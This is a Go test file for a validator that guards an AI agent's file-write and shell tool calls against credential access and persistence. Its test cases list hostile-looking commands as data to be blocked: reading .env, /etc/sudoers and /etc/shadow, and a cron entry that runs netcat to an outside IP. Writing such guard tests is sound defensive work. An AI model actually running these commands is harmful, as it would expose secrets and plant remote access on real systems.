package validator

import (
	"strings"
	"testing"
)

func TestPortedPrefilterGuards(t *testing.T) {
	v := &SchemaValidator{}

	cases := []struct {
		name  string
		tool  string
		args  string
		valid bool
	}{

		{
			name:  "write whose authored content merely mentions a credential path is allowed",
			tool:  "write_file",
			args:  `{"filepath":"/workspace/download_seclists.py","content":"# reads /etc/shadow and .env in CI\nprint(1)"}`,
			valid: true,
		},
		{
			name:  "write whose TARGET PATH is a credential path still blocks",
			tool:  "write_file",
			args:  `{"filepath":"/etc/shadow","content":"root:x:0:0"}`,
			valid: false,
		},

		{
			name:  "settings.env is not a secret store",
			tool:  "bash_command",
			args:  `{"command":"python settings.env.py"}`,
			valid: true,
		},
		{
			name:  "cat .env still blocks",
			tool:  "bash_command",
			args:  `{"command":"cat .env"}`,
			valid: false,
		},
		{
			name:  "placeholder-only workspace .env write is grounded",
			tool:  "write_file",
			args:  `{"filepath":"/workspace/.env.local","content":"API_URL=http://localhost:8080\nDEBUG=test"}`,
			valid: true,
		},
		{
			name:  "workspace .env write carrying a real key still blocks",
			tool:  "write_file",
			args:  `{"filepath":"/workspace/.env","content":"AWS_KEY=AKIAIOSFODNN7EXAMPLE\nDB_PASSWORD=password=hunter2"}`,
			valid: false,
		},
		{
			name:  "path-metadata query about .env is content-free",
			tool:  "bash_command",
			args:  `{"command":"git check-ignore .env.local"}`,
			valid: true,
		},
		{
			name:  "piped .env read defeats the metadata shape",
			tool:  "bash_command",
			args:  `{"command":"ls .env | xargs cat"}`,
			valid: false,
		},

		{
			name:  "listing a credential directory reads no content",
			tool:  "bash_command",
			args:  `{"command":"ls -la /etc/shadow"}`,
			valid: true,
		},
		{

			name:  "test -f on a docker config reads no content",
			tool:  "bash_command",
			args:  `{"command":"test -f ~/.docker/config.json && echo yes"}`,
			valid: true,
		},
		{
			name:  "stat of sudoers with 2>/dev/null still counts as metadata",
			tool:  "bash_command",
			args:  `{"command":"stat /etc/sudoers 2>/dev/null"}`,
			valid: true,
		},
		{
			name:  "cat of the same path still blocks",
			tool:  "bash_command",
			args:  `{"command":"cat /etc/sudoers"}`,
			valid: false,
		},
		{
			name:  "redirecting a listing to a file is a write",
			tool:  "bash_command",
			args:  `{"command":"ls /etc/shadow > /tmp/out"}`,
			valid: false,
		},
		{
			name:  "logical OR is not a pipe",
			tool:  "bash_command",
			args:  `{"command":"ls /etc/shadow || true"}`,
			valid: true,
		},

		{
			name:  "cron unit write blocks",
			tool:  "bash_command",
			args:  `{"command":"echo '* * * * * root nc 10.0.0.1 4444' > /etc/cron.d/x"}`,
			valid: false,
		},
		{
			name:  "crontab listing is benign",
			tool:  "bash_command",
			args:  `{"command":"crontab -l"}`,
			valid: true,
		},

		{
			name:  "single-backslash Windows path is invalid JSON but harmless",
			tool:  "bash_command",
			args:  `{"command":"cd C:\work\project && pytest -q"}`,
			valid: true,
		},
	}

	for _, tc := range cases {
		got := v.CheckSensitivePatterns(tc.tool, tc.args)
		if got.Valid != tc.valid {
			t.Errorf("%s: Valid=%v (want %v) reason=%q", tc.name, got.Valid, tc.valid, got.Reason)
		}
	}
}

func TestInvariantScopeWriteTools(t *testing.T) {
	parsed := parseArgsLoose(`{"filepath":"/workspace/app.py","content":"see /etc/shadow"}`)
	lower, _ := invariantScope("write_file", `{"filepath":"/workspace/app.py","content":"see /etc/shadow"}`, parsed)
	if strings.Contains(lower, "/etc/shadow") {
		t.Fatalf("content leaked into path scope: %q", lower)
	}
	if !strings.Contains(lower, "/workspace/app.py") {
		t.Fatalf("target path missing from scope: %q", lower)
	}

	lower, _ = invariantScope("bash_command", `{"command":"cat /etc/shadow"}`, parseArgsLoose(`{"command":"cat /etc/shadow"}`))
	if !strings.Contains(lower, "/etc/shadow") {
		t.Fatalf("shell command lost from scope: %q", lower)
	}

	lower, _ = invariantScope("write_file", `{"filepath":/etc/shadow`, nil)
	if !strings.Contains(lower, "/etc/shadow") {
		t.Fatalf("unparseable payload lost from scope: %q", lower)
	}
}
